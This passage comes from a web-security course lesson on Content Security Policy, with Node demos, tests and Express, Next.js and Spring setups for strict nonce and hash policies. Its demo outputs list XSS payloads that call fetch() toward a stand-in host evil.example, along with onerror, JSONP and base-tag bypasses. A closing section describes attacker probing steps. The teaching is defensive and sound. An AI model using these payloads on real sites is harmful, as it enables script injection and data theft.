  <li><code>import crypto from 'node:crypto'</code> loads Node&#39;s built-in cryptography module: <code>crypto.randomBytes(16).toString('base64')</code> generates 16 cryptographically random bytes (128 bits) as a Base64 string, and <code>crypto.createHash('sha256').update(str, 'utf8').digest('base64')</code> computes a SHA-256 hash.</li>
  <li><code>new Map()</code> stores key-value pairs (like directive name → source list) without prototype key collisions, and <code>export function ...</code> lets our later scripts and tests import functions cleanly.</li>
</ul>

<h4>Demo 1: Watch 4 weak or incomplete CSP headers get bypassed</h4>
<p>Run <code>node chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</code>. Note that <code>evaluateCsp()</code> is a transparent <strong>teaching simulator</strong> (not a real browser engine; inspect the full file in <code>chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</code>) that models key browser CSP decision rules — including duplicate directives keeping only the first occurrence, <code>default-src</code> NOT covering <code>base-uri</code>, and <code>'strict-dynamic'</code> ignoring host allowlists and <code>'self'</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs (teaching simulator — see full file in chay/)</span>
<span class="tok-comment">// Run: node chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</span>

export function parseCsp(headerValue) {
  const directives = new Map();
  if (!headerValue) return directives;
  for (const part of headerValue.split(';')) {
    const tokens = part.trim().split(/&#92;s+/).filter(Boolean);
    if (tokens.length === 0) continue;
    const name = tokens[0].toLowerCase();
    <span class="tok-comment">// Per CSP spec: if a directive appears twice, browser keeps only the FIRST one</span>
    if (!directives.has(name)) directives.set(name, tokens.slice(1));
  }
  return directives;
}

export function evaluateCsp(headerValue, event) {
  if (!headerValue) return { allowed: true, reason: 'No CSP header present' };
  const csp = parseCsp(headerValue);

  <span class="tok-comment">// Check &lt;base href="..."&gt; (default-src does NOT cover base-uri!)</span>
  if (event.kind === 'base-tag') {
    const baseUri = csp.get('base-uri');
    if (!baseUri) return { allowed: true, reason: 'base-uri omitted (default-src does NOT cover base-uri)' };
    if (baseUri.includes("'none'")) return { allowed: false, reason: "Blocked by base-uri 'none'" };
    if (baseUri.includes("'self'") &amp;&amp; event.origin === event.pageOrigin) {
      return { allowed: true, reason: "Matches base-uri 'self'" };
    }
    return { allowed: false, reason: &#96;Blocked by base-uri &#36;{baseUri.join(' ')}&#96; };
  }

  <span class="tok-comment">// (connect-src check omitted here for brevity; see full file in chay/sec-2-4-csp/)</span>
  const scriptSrc = csp.get('script-src') ?? csp.get('default-src');
  if (!scriptSrc) return { allowed: true, reason: 'Neither script-src nor default-src set' };

  const hasStrictDynamic = scriptSrc.includes("'strict-dynamic'");
  const hasNonceOrHash = scriptSrc.some(
    (s) =&gt; s.startsWith("'nonce-") || s.startsWith("'sha256-") || s.startsWith("'sha384-") || s.startsWith("'sha512-")
  );

  <span class="tok-comment">// 1. Inline script or inline event handler (&lt;img onerror=...&gt;)</span>
  if (event.kind === 'inline-script' || event.kind === 'inline-handler') {
    if (event.kind === 'inline-script' &amp;&amp; event.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{event.nonce}'&#96;)) {
      return { allowed: true, reason: &#96;Matches 'nonce-&#36;{event.nonce}'&#96; };
    }
    if (event.kind === 'inline-script' &amp;&amp; event.hash &amp;&amp; scriptSrc.includes(&#96;'&#36;{event.hash}'&#96;)) {
      return { allowed: true, reason: &#96;Matches '&#36;{event.hash}'&#96; };
    }
    <span class="tok-comment">// In CSP Level 2+, a nonce/hash or 'strict-dynamic' causes 'unsafe-inline' to be IGNORED</span>
    if (scriptSrc.includes("'unsafe-inline'") &amp;&amp; !hasNonceOrHash &amp;&amp; !hasStrictDynamic) {
      return { allowed: true, reason: "Allowed because 'unsafe-inline' is active without nonce/hash" };
    }
    return { allowed: false, reason: 'Blocked inline execution by script-src' };
  }

  <span class="tok-comment">// 2. External script (&lt;script src="..."&gt;)</span>
  if (event.kind === 'external-script') {
    if (event.nonce &amp;&amp; scriptSrc.includes(&#96;'nonce-&#36;{event.nonce}'&#96;)) {
      return { allowed: true, reason: &#96;Matches 'nonce-&#36;{event.nonce}'&#96; };
    }
    <span class="tok-comment">// With 'strict-dynamic', the browser IGNORES host allowlists and 'self'</span>
    if (hasStrictDynamic) {
      if (event.dynamicallyInsertedByTrustedScript) {
        return { allowed: true, reason: "Trusted via 'strict-dynamic' propagation" };
      }
      return { allowed: false, reason: "Blocked: 'strict-dynamic' ignores host allowlists and 'self'" };
    }
    if (scriptSrc.includes("'self'") &amp;&amp; event.origin === event.pageOrigin) {
      return { allowed: true, reason: "Matches 'self' host allowlist" };
    }
    if (scriptSrc.includes(event.origin) || scriptSrc.includes('*')) {
      return { allowed: true, reason: &#96;Matches allowed host &#36;{event.origin}&#96; };
    }
    return { allowed: false, reason: &#96;Blocked external origin &#36;{event.origin}&#96; };
  }
  return { allowed: false, reason: 'Blocked by default' };
}</code></pre>

<div class="out">=== DEMO 1: 4 CAU HINH CSP YEU VA CACH KE TAN CONG VUOT QUA ===

Case 1: Khong co header CSP
  Header : (none)
  Attack : Injected &lt;script&gt;fetch("https://evil.example/steal")&lt;/script&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; No CSP header present

Case 2: Co CSP nhung bat 'unsafe-inline'
  Header : default-src 'self'; script-src 'self' 'unsafe-inline'
  Attack : Injected &lt;img src=x onerror="fetch('https://evil.example/steal')"&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; Allowed because 'unsafe-inline' is active without nonce/hash

Case 3: Host allowlist cho phep CDN cong cong (co endpoint JSONP)
  Header : default-src 'self'; script-src 'self' https://cdn.example.test
  Attack : Injected &lt;script src="https://cdn.example.test/jsonp?callback=stealSession"&gt;&lt;/script&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; Matches allowed host https://cdn.example.test

Case 4a: Nonce tinh (dung lai giua cac request)
  Header : script-src 'nonce-STATIC123456' 'strict-dynamic'
  Attack : Attacker doc nonce tinh tu response truoc -&gt; chen &lt;script nonce="STATIC123456"&gt;...&lt;/script&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; Matches 'nonce-STATIC123456'

Case 4b: Co nonce + default-src nhung QUEN base-uri
  Header : default-src 'self'; script-src 'nonce-FreshOnce999' 'strict-dynamic'
  Attack : Injected &lt;base href=&quot;https://evil.example/&quot;&gt; de be lai &lt;script src="/app.js" nonce="FreshOnce999"&gt;
  Result : [BYPASSED - CHAY DUOC!] -&gt; base-uri omitted (default-src does NOT cover base-uri)</div>

<p>Read every line of that output carefully: in Case 2, <code>'unsafe-inline'</code> let an injected <code>&lt;img onerror&gt;</code> fire; in Case 3, trusting a public CDN allowed a JSONP endpoint straight through; and in Case 4b, forgetting <code>base-uri 'none'</code> left a door open even when <code>default-src 'self'</code> and a fresh nonce were both configured!</p>

<h4>Demo 2: Build Strict CSP with per-request Nonce + <code>'strict-dynamic'</code> and static SHA-256 Hash</h4>
<p>Now run <code>node chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</code>. Watch how every single attack from Demo 1 gets blocked — AND notice two real-world subtleties right in the output: (1) forgetting <code>nonce</code> on your own <code>/static/legacy.js</code> gets blocked when <code>'strict-dynamic'</code> is enabled; (2) adding just <strong>one trailing space</strong> to a hashed inline script produces a completely different SHA-256 digest and gets blocked!</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs (core functions)</span>
<span class="tok-comment">// Run: node chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</span>
import crypto from 'node:crypto';
import { evaluateCsp } from './01-lo-hong-csp-yeu-va-bo-qua.mjs';

<span class="tok-comment">// 1. Mint a fresh 128-bit cryptographically secure nonce on EVERY HTTP response</span>
export function generateCspNonce() {
  return crypto.randomBytes(16).toString('base64');
}

<span class="tok-comment">// 2. Build production Strict CSP header</span>
export function buildStrictNonceCsp(nonce, { reportOnly = false } = {}) {
  const directives = [
    "default-src 'self'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic'&#96;,
    <span class="tok-comment">// Nonce &lt;style&gt; tags; if React inline styles / UI libs need it, use 'unsafe-inline' for styles only temporarily once script-src is locked</span>
    &#96;style-src 'self' 'nonce-&#36;{nonce}'&#96;,
    "img-src 'self' data: https://media.labflow.local",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "form-action 'self'",
    'report-uri /api/csp-report',
    'report-to csp-endpoint',
  ];
  return {
    headerName: reportOnly ? 'Content-Security-Policy-Report-Only' : 'Content-Security-Policy',
    headerValue: directives.join('; '),
  };
}

<span class="tok-comment">// 3. Compute exact SHA-256 hash for static-page inline script</span>
export function computeScriptSha256(scriptBody) {
  const digest = crypto.createHash('sha256').update(scriptBody, 'utf8').digest('base64');
  return &#96;sha256-&#36;{digest}&#96;;
}</code></pre>

<div class="out">=== PHAN A: STRICT CSP VOI NONCE DONG + STRICT-DYNAMIC ===

Request 1 nonce (128 bits): GM9mPAv1Bo8t/+IbU8zhwQ==
Request 2 nonce (128 bits): MxMTcK4lCRpuxn3a+rkmfA==
Nonce trung nhau? KHONG (AN TOAN)
Header: Content-Security-Policy: default-src 'self'; script-src 'nonce-MxMTcK4lCRpuxn3a+rkmfA==' 'strict-dynamic'; style-src 'self' 'nonce-MxMTcK4lCRpuxn3a+rkmfA=='; img-src 'self' data: https://media.labflow.local; connect-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'; report-uri /api/csp-report; report-to csp-endpoint

[ALLOW] Hop le: &lt;script nonce=res2.nonce src="/static/app.js"&gt;
        -&gt; Matches 'nonce-MxMTcK4lCRpuxn3a+rkmfA=='
[ALLOW] Hop le: script con do app.js tao bang document.createElement('script')
        -&gt; Trusted via 'strict-dynamic' propagation
[BLOCK] Bay cau hinh: &lt;script src="/static/legacy.js"&gt; (QUEN gan nonce khi bat strict-dynamic)
        -&gt; Blocked: 'strict-dynamic' ignores host allowlists and 'self'
[BLOCK] Tan cong 1: Injected &lt;script&gt;alert(1)&lt;/script&gt; (khong co nonce)
        -&gt; Blocked inline execution by script-src
[BLOCK] Tan cong 2: Dung lai nonce cu cua Request 1 tren Request 2
        -&gt; Blocked inline execution by script-src
[BLOCK] Tan cong 3: Injected &lt;img src=x onerror="steal()"&gt;
        -&gt; Blocked inline execution by script-src
[BLOCK] Tan cong 4: Injected &lt;script src="https://cdn.example.test/jsonp?cb=pwn"&gt;
        -&gt; Blocked: 'strict-dynamic' ignores host allowlists and 'self'
[BLOCK] Tan cong 5: Injected &lt;base href=&quot;https://evil.example/&quot;&gt;
        -&gt; Blocked by base-uri 'none'

=== PHAN B: HASH-BASED CSP CHO TRANG TINH (SSG / NGINX) ===

Static CSP : default-src 'self'; script-src 'sha256-nNoDk1IArGcpZ7jex4gHehJ95Th18XJDNaT2EIlmtkw=' 'strict-dynamic'; object-src 'none'; base-uri 'none'
[ALLOW] Script khop tung byte  : sha256-nNoDk1IArGcpZ7jex4gHehJ95Th18XJDNaT2EIlmtkw= -&gt; Matches 'sha256-nNoDk1IArGcpZ7jex4gHehJ95Th18XJDNaT2EIlmtkw='
[BLOCK] Them 1 dau cach cuoi  : sha256-rlAB+X4OEWw8BXp0jUHB4oYrHhgLxW5YY7Xm9q4aNWA= -&gt; Blocked inline execution by script-src
[BLOCK] Script XSS bi chen    : sha256-lduQifOzdFNR+fyo8sBmx1SipE+2KojLs81aWr4ELyE= -&gt; Blocked inline execution by script-src</div>

<h4>Demo 3: Build a hardened Report-Only collector &amp; rollout readiness gate</h4>
<p>Run <code>node chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs</code>. Notice how our collector parses BOTH legacy <code>application/csp-report</code> (<code>report-uri</code>) and modern <code>application/reports+json</code> (<code>Reporting-Endpoints</code> / <code>report-to</code>), redacts <code>?token=...</code> from <code>document-uri</code> before logging, filters out <code>chrome-extension://</code> noise, alerts on suspicious inline XSS attempts, rejects oversized spam payloads (&gt; 8 KB), and refuses to flip to Enforce while actionable app bugs remain:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs (core collector logic)</span>
<span class="tok-comment">// Run: node chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs</span>
const MAX_REPORT_BYTES = 8 * 1024;
const EXTENSION_PREFIXES = ['chrome-extension:', 'moz-extension:', 'safari-extension:', 'safari-web-extension:'];

export function redactUri(rawUri) {
  if (!rawUri || typeof rawUri !== 'string') return '(empty)';
  try {
    const u = new URL(rawUri);
    for (const key of ['token', 'code', 'key', 'email']) {
      if (u.searchParams.has(key)) u.searchParams.set(key, '[REDACTED]');
    }
    return u.toString();
  } catch {
    return rawUri.slice(0, 120);
  }
}

export function classifyReport(report) {
  if (EXTENSION_PREFIXES.some((p) =&gt; report.blockedUri.startsWith(p))) {
    return 'IGNORE_EXTENSION_NOISE';
  }
  if (report.blockedUri.includes('evil.example') || report.scriptSample.includes('fetch(')) {
    return 'SECURITY_ALERT';
  }
  return 'APP_BUG_FIX_BEFORE_ENFORCE';
}

export function normalizeCspReports(raw) {
  if (Buffer.byteLength(raw, 'utf8') &gt; MAX_REPORT_BYTES) throw new Error('REPORT_TOO_LARGE');
  const payload = JSON.parse(raw);
  const items = Array.isArray(payload) ? payload.filter(x =&gt; x?.type === 'csp-violation')
    .map(x =&gt; x.body) : [payload?.['csp-report']];
  return items.filter(x =&gt; x &amp;&amp; typeof x === 'object').map(x =&gt; ({
    documentUri: redactUri(x['document-uri'] ?? x.documentURL),
    blockedUri: String(x['blocked-uri'] ?? x.blockedURL ?? ''),
    scriptSample: String(x['script-sample'] ?? x.sample ?? '')
  }));
}</code></pre>

<div class="out">=== DEMO 3: REPORT-ONLY COLLECTOR &amp; DANH GIA SAN SANG ENFORCE ===

Header dang chay o Giai doan 2 (khong chan nguoi dung):
  Reporting-Endpoints: csp-endpoint="https://labflow.local/api/csp-report"
  Content-Security-Policy-Report-Only: default-src 'self'; script-src 'nonce-demo' 'strict-dynamic' 'report-sample'; object-src 'none'; base-uri 'none'; report-uri /api/csp-report; report-to csp-endpoint

Event 1 (legacy report-uri): Nut bam inline cua app cu chua bo onclick
  -&gt; [APP_BUG_FIX_BEFORE_ENFORCE] (csp-report (legacy)) directive=script-src-attr blocked=inline
     doc=https://labflow.local/rooms/B301?token=%5BREDACTED%5D sample="bookRoom(301)"

Event 2 (Reporting API): Extension trinh duyet cua nguoi dung tu chen script
  -&gt; [IGNORE_EXTENSION_NOISE] (reports+json (Reporting API)) directive=script-src-elem blocked=chrome-extension://abcdef123456/content-helper.js
     doc=https://labflow.local/dashboard

Event 3 (Reporting API): Dau hieu inline XSS co gang ro ri du lieu toi mien la
  -&gt; [SECURITY_ALERT] (reports+json (Reporting API)) directive=script-src-elem blocked=inline
     doc=https://labflow.local/comments sample="fetch("https://evil.example/exfil")"

Event 4 (Spam/DoS): Payload rac qua 8 KB gui vao endpoint bao cao
  -&gt; [REJECTED] Payload vuot gioi han 8192 bytes

--- Tong ket dot theo doi Report-Only ---
App bugs can sua truoc khi enforce : 1
Nhieu extension da loc bo          : 1
Canh bao bao mat (dieu tra ngay!)  : 1
Payload rac/qua co da chan         : 1
San sang chuyen sang Enforce?      : CHUA -&gt; sua het appBugs truoc!</div>

<h4>Demo 4: Automated CI regression test suite (<code>node --test</code>)</h4>
<p>Security headers silently regress all the time when someone refactors middleware or adds a marketing script. Run <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> to lock your CSP invariants in CI:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</span>
<span class="tok-comment">// Run: node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { parseCsp, evaluateCsp } from './01-lo-hong-csp-yeu-va-bo-qua.mjs';
import { generateCspNonce, buildStrictNonceCsp, computeScriptSha256 } from './02-strict-csp-nonce-va-hash.mjs';
import { normalizeCspReports, classifyReport } from './03-report-only-va-trien-khai-dan.mjs';

test('1. Nonce sinh ra co it nhat 128 bit va khong trung nhau giua 2 request', () =&gt; {
  const n1 = generateCspNonce();
  const n2 = generateCspNonce();
  assert.notEqual(n1, n2);
  assert.ok(Buffer.from(n1, 'base64').length &gt;= 16);
  assert.ok(Buffer.from(n2, 'base64').length &gt;= 16);
});

test('2. Strict CSP bat buoc co object-src none, base-uri none, frame-ancestors none va khong co unsafe-eval', () =&gt; {
  const nonce = generateCspNonce();
  const { headerName, headerValue } = buildStrictNonceCsp(nonce);
  assert.equal(headerName, 'Content-Security-Policy');
  const csp = parseCsp(headerValue);
  assert.deepEqual(csp.get('object-src'), ["'none'"]);
  assert.deepEqual(csp.get('base-uri'), ["'none'"]);
  assert.deepEqual(csp.get('frame-ancestors'), ["'none'"]);
  assert.equal(csp.get('script-src')?.includes("'unsafe-eval'"), false);
  assert.equal(csp.get('script-src')?.includes("'unsafe-inline'"), false);
});

test('3. Only the matching nonce authorizes this inline script', () =&gt; {
  const nonce = generateCspNonce();
  const { headerValue } = buildStrictNonceCsp(nonce);
  const allowed = event =&gt; evaluateCsp(headerValue, event).allowed;
  assert.equal(allowed({ kind: 'inline-script', nonce }), true);
  for (const kind of ['inline-handler', 'inline-script', 'external-script', 'base-tag']) {
    assert.equal(allowed({ kind }), false);
  }
});

test('4. The static script hash covers every byte', () =&gt; {
  const text = 'bookRoom(301)';
  const header = "script-src '" + computeScriptSha256(text) + "'";
  const allows = body =&gt; evaluateCsp(header, {
    kind: 'inline-script', hash: computeScriptSha256(body)
  }).allowed;
  assert.equal(allows(text), true);
  assert.equal(allows(text + ' '), false);
});

test('5. Redact the query token and classify extension noise', () =&gt; {
  const url = 'https://labflow.local/rooms/B301?token=demo';
  const [legacy] = normalizeCspReports(JSON.stringify({
    'csp-report': { 'document-uri': url, 'blocked-uri': 'inline' }
  }));
  assert.equal(new URL(legacy.documentUri).searchParams.get('token'), '[REDACTED]');
  assert.equal(classifyReport(legacy), 'APP_BUG_FIX_BEFORE_ENFORCE');
  const [modern] = normalizeCspReports(JSON.stringify([
    { type: 'csp-violation', body: { blockedURL: 'chrome-extension:' } }
  ]));
  assert.equal(classifyReport(modern), 'IGNORE_EXTENSION_NOISE');
});

test('6. Reject reports larger than 8 KiB before parsing', () =&gt; {
  assert.throws(() =&gt; normalizeCspReports(' '.repeat(8193)), /REPORT_TOO_LARGE/);
});</code></pre>

<div class="out">✔ 1. Nonce sinh ra co it nhat 128 bit va khong trung nhau giua 2 request (0.557833ms)
✔ 2. Strict CSP bat buoc co object-src none, base-uri none, frame-ancestors none va khong co unsafe-eval (0.4855ms)
✔ 3. Only the matching nonce authorizes this inline script (0.192083ms)
✔ 4. The static script hash covers every byte (0.665625ms)
✔ 5. Redact the query token and classify extension noise (0.262666ms)
✔ 6. Reject reports larger than 8 KiB before parsing (0.197709ms)
ℹ tests 6
ℹ suites 0
ℹ pass 6
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 61.483417</div>

<h4>Want to see a real browser block a script live in Chrome DevTools?</h4>
<p>Save this tiny local server on your own machine (illustrative snippet — does not run inside this lesson&#39;s sandbox; uses the exact same nonce header as Demo 2), run it with <code>node csp-local-demo.mjs</code>, open <code>http://127.0.0.1:18524/</code> in Chrome, and press <strong>F12 → Console</strong> to watch Chrome execute the nonced script and refuse the injected script in bright red — then switch <code>?mode=report-only</code> to watch it log without blocking:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative local browser demo (does not run here; same behaviour as Demo 2 &amp; Demo 3)</span>
import http from 'node:http';
import crypto from 'node:crypto';

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1:18524');
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/csp-report') {
    let body = '';
    req.on('data', (chunk) =&gt; { if (body.length &lt; 8192) body += chunk; });
    req.on('end', () =&gt; {
      console.log('[CSP REPORT RECEIVED]', body);
      res.writeHead(204).end();
    });
    return;
  }

  const nonce = crypto.randomBytes(16).toString('base64');
  const headerName = url.searchParams.get('mode') === 'report-only'
    ? 'Content-Security-Policy-Report-Only'
    : 'Content-Security-Policy';
  const policy = [
    "default-src 'self'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic' 'report-sample'&#96;,
    "object-src 'none'",
    "base-uri 'none'",
    'report-uri /api/csp-report',
  ].join('; ');

  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', [headerName]: policy });
  res.end(&#96;&lt;!doctype html&gt;&lt;html&gt;&lt;body&gt;
    &lt;h1&gt;Local CSP Demo (127.0.0.1:18524)&lt;/h1&gt;
    &lt;script nonce="&#36;{nonce}"&gt;console.log('ALLOWED: trusted script with matching nonce');&lt;/script&gt;
    &lt;script&gt;console.log('BLOCKED IN ENFORCE MODE: injected script without nonce');&lt;/script&gt;
  &lt;/body&gt;&lt;/html&gt;&#96;);
});

server.listen(18524, '127.0.0.1', () =&gt; console.log('Open http://127.0.0.1:18524/'));</code></pre>

<h3>6. Real-world setup across Express, Next.js, Nginx, and Spring Boot / Java</h3>
<p>Knowing CSP theory is half the battle; wiring per-request nonces cleanly into your actual stack is the other half. All three snippets below are illustrative (they do not run without framework dependencies; they implement the exact nonce &amp; Report-Only architecture from Demos 2 and 3).</p>

<h4>Express + Helmet (Node.js)</h4>
<p>Generate the nonce in an early middleware, store it on <code>res.locals.cspNonce</code> (Express&#39;s per-request scratchpad object), and let <code>helmet</code> interpolate it dynamically on every response:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative Express + Helmet setup (does not run here; same behaviour as Demo 2)</span>
import crypto from 'node:crypto';
import express from 'express';
import helmet from 'helmet';

const app = express();

app.use((req, res, next) =&gt; {
  res.locals.cspNonce = crypto.randomBytes(16).toString('base64');
  next();
});

app.use(
  helmet.contentSecurityPolicy({
    useDefaults: false,
    reportOnly: process.env.CSP_REPORT_ONLY === 'true',
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: [(req, res) =&gt; &#96;'nonce-&#36;{res.locals.cspNonce}'&#96;, "'strict-dynamic'"],
      <span class="tok-comment">// Nonce &lt;style&gt; tags; allow 'unsafe-inline' for styles only temporarily if UI libs inject inline style attributes</span>
      styleSrc: ["'self'", (req, res) =&gt; &#96;'nonce-&#36;{res.locals.cspNonce}'&#96;],
      imgSrc: ["'self'", 'data:', 'https://media.yourapp.com'],
      connectSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
      formAction: ["'self'"],
      reportUri: ['/api/csp-report'],
    },
  })
);</code></pre>

<h4>Next.js App Router (<code>middleware.ts</code>) and Nginx</h4>
<p>In Next.js (<a href="/courses/nextjs">Next.js course</a>), generate the nonce inside <code>middleware.ts</code>, attach it to both the outgoing <code>Content-Security-Policy</code> response header AND a forwarded request header (<code>x-nonce</code>) so Server Components can read it via <code>(await headers()).get('x-nonce')</code> and pass it to <code>&lt;Script nonce={nonce} /&gt;</code>. Always pair it with <code>export const config = { matcher: [...] }</code> (from the official Next.js CSP guide) so middleware skips static chunks (<code>_next/static</code>), optimised images (<code>_next/image</code>), API routes, and prefetch requests. Remember three real-world Next.js details: (1) this snippet is a simplified starting point — real apps using React <code>style={{ ... }}</code> props or CSS-in-JS libraries often break under strict <code>style-src 'self'</code>, so nonce <code>&lt;style&gt;</code> tags (or allow <code>'unsafe-inline'</code> in <code>style-src</code> only as a temporary step once <code>script-src</code> is locked); (2) nonce-based CSP forces <strong>dynamic rendering</strong> on matched routes because every response needs a fresh nonce (for purely static marketing pages, use hash-based CSP or static nginx headers instead); (3) local <code>next dev</code> requires <code>'unsafe-eval'</code> for React Fast Refresh/source maps — gate it strictly behind <code>process.env.NODE_ENV === 'development'</code> so it <strong>never</strong> ships to production!</p>

<pre><code class="language-javascript"><span class="tok-comment">// Simplified Next.js middleware.ts adapted from official Next.js CSP docs (illustrative; does not run here)</span>
import { NextResponse } from 'next/server';

export function middleware(request) {
  const bytes = new Uint8Array(16);
  crypto.getRandomValues(bytes);
  const nonce = btoa(String.fromCharCode(...bytes));
  const isDev = process.env.NODE_ENV === 'development';

  const cspHeader = [
    "default-src 'self'",
    &#96;script-src 'nonce-&#36;{nonce}' 'strict-dynamic'&#36;{isDev ? " 'unsafe-eval'" : ''}&#96;,
    <span class="tok-comment">// Nonce &lt;style&gt; tags; real Next.js apps with React inline styles may temporarily need 'unsafe-inline' in style-src</span>
    &#96;style-src 'self' 'nonce-&#36;{nonce}'&#96;,
    "img-src 'self' blob: data: https://media.yourapp.com",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
  ].join('; ');

  const requestHeaders = new Headers(request.headers);
  requestHeaders.set('x-nonce', nonce);
  requestHeaders.set('Content-Security-Policy', cspHeader);

  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set('Content-Security-Policy', cspHeader);
  return response;
}

<span class="tok-comment">// Standard Next.js matcher: skip API routes, static bundles, image optimizer, favicon, and prefetch requests</span>
export const config = {
  matcher: [
    {
      source: '/((?!api|_next/static|_next/image|favicon.ico).*)',
      missing: [
        { type: 'header', key: 'next-router-prefetch' },
        { type: 'header', key: 'purpose', value: 'prefetch' },
      ],
    },
  ],
};</code></pre>

<p><em>Nginx tip (<a href="/courses/nginx">Nginx course</a>):</em> when nginx proxies dynamic requests to Next.js or Express, let the Node app own <code>Content-Security-Policy</code> so nginx does not send a second conflicting static CSP header. On static HTML sites served straight from nginx, add <code>add_header Content-Security-Policy "default-src 'self'; script-src 'sha256-...' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;</code> — note the trailing <code>always</code> flag, which ensures nginx sends CSP on <code>4xx</code>/<code>5xx</code> error pages too (error pages can otherwise become reflected XSS targets!).</p>

<h4>In Spring Boot / Java: Spring Security 6+ + <code>OncePerRequestFilter</code> + Thymeleaf</h4>
<p>If you build Java backends (<a href="/courses/spring-boot">Spring Boot course</a>), Spring Security provides first-class CSP support. Quick Java syntax primer: <code>@Component</code> marks the class so Spring automatically registers it into the HTTP filter chain, <code>OncePerRequestFilter</code> guarantees a filter runs at most once per HTTP request, and <code>SecureRandom</code> is Java&#39;s cryptographically secure random generator (equivalent to Node&#39;s <code>crypto.randomBytes</code>). Note: this Java snippet is illustrative and does not run in our Node demo folder; it implements the same per-request nonce pattern as Demo 2:</p>

<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot / Spring Security 6+ per-request nonce filter</span>
<span class="tok-comment">// (does not run here; same per-request nonce pattern as Demo 2)</span>
import jakarta.servlet.FilterChain;
import jakarta.servlet.ServletException;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import org.springframework.stereotype.Component;
import org.springframework.web.filter.OncePerRequestFilter;
import java.io.IOException;
import java.security.SecureRandom;
import java.util.Base64;

@Component
public class CspNonceFilter extends OncePerRequestFilter {
    private static final SecureRandom SECURE_RANDOM = new SecureRandom();

    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        byte[] bytes = new byte[16]; // 128 bits
        SECURE_RANDOM.nextBytes(bytes);
        String nonce = Base64.getEncoder().encodeToString(bytes);

        <span class="tok-comment">// Expose nonce to Thymeleaf templates: &lt;script th:attr="nonce=&#36;{cspNonce}" src="/js/app.js"&gt;&lt;/script&gt;</span>
        req.setAttribute("cspNonce", nonce);

        String policy = "default-src 'self'; script-src 'nonce-" + nonce
                + "' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'";
        <span class="tok-comment">// During phased rollout, switch header name to "Content-Security-Policy-Report-Only"</span>
        res.setHeader("Content-Security-Policy", policy);

        chain.doFilter(req, res);
    }
}

<span class="tok-comment">// For static CSP without dynamic nonces, Spring Security 6+ also supports DSL directly:</span>
<span class="tok-comment">// http.headers(h -&gt; h.contentSecurityPolicy(csp -&gt; csp</span>
<span class="tok-comment">//     .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'")</span>
<span class="tok-comment">//     .reportOnly()));</span></code></pre>

<h3>7. The attacker&#39;s view: testing &amp; bypassing CSP, real-world breaches, and student-project lessons</h3>

<h4>How attackers (and security engineers) inspect and test CSP</h4>
<p>Before trying an XSS payload, an attacker runs a single header check (<code>curl -sI https://target.example/ | grep -i content-security-policy</code>) or checks the Network tab in Chrome DevTools, then pastes the header into an automated analyser such as <strong>Google CSP Evaluator</strong> (or scans with <strong>OWASP ZAP</strong> — see <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>) hunting for five quick wins:</p>
<ol>
  <li>Standalone <code>'unsafe-inline'</code> or <code>'unsafe-eval'</code> in <code>script-src</code>.</li>
  <li>Wildcards (<code>*</code>, <code>https:</code>, <code>data:</code>) or public CDNs hosting JSONP/AngularJS gadgets inside host-allowlist <code>script-src</code>.</li>
  <li>Static or cached nonces (request the same page twice and compare the <code>nonce-</code> value!).</li>
  <li>Missing <code>object-src 'none'</code> or missing <code>base-uri 'none'</code>.</li>
  <li>Overly wide <code>connect-src</code> or missing <code>default-src</code> allowing stolen data to leave the browser freely.</li>
</ol>

<h4>Real-world incidents (with verified sources)</h4>
<ul>
